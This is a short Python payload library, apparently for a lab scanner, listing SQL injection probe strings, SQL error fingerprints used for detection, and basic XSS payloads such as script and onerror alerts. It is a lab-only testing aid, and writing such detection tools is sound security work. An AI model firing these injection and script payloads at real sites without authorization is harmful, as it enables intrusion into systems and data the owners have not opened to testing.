"""Payload library — small, recognizable, lab-only."""
SQLI_ERROR = ["'", "\"", "' OR '1'='1' -- ", "\" OR \"1\"=\"1\" -- ", "') OR ('1'='1"]
SQLI_BOOL_TRUE = ["1' AND '1'='1", "1 OR 1=1"]
SQLI_BOOL_FALSE = ["1' AND '1'='2", "1 AND 1=2"]
SQL_ERROR_FINGERPRINTS = [
    "you have an error in your sql syntax",
    "warning: mysql_",
    "unclosed quotation mark",
    "sqlstate",
    "pg_query",
    "sqlite3.operationalerror",
]
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><svg/onload=alert(1)>",
    "javascript:alert(1)",
    "<img src=x onerror=alert(1)>",
]
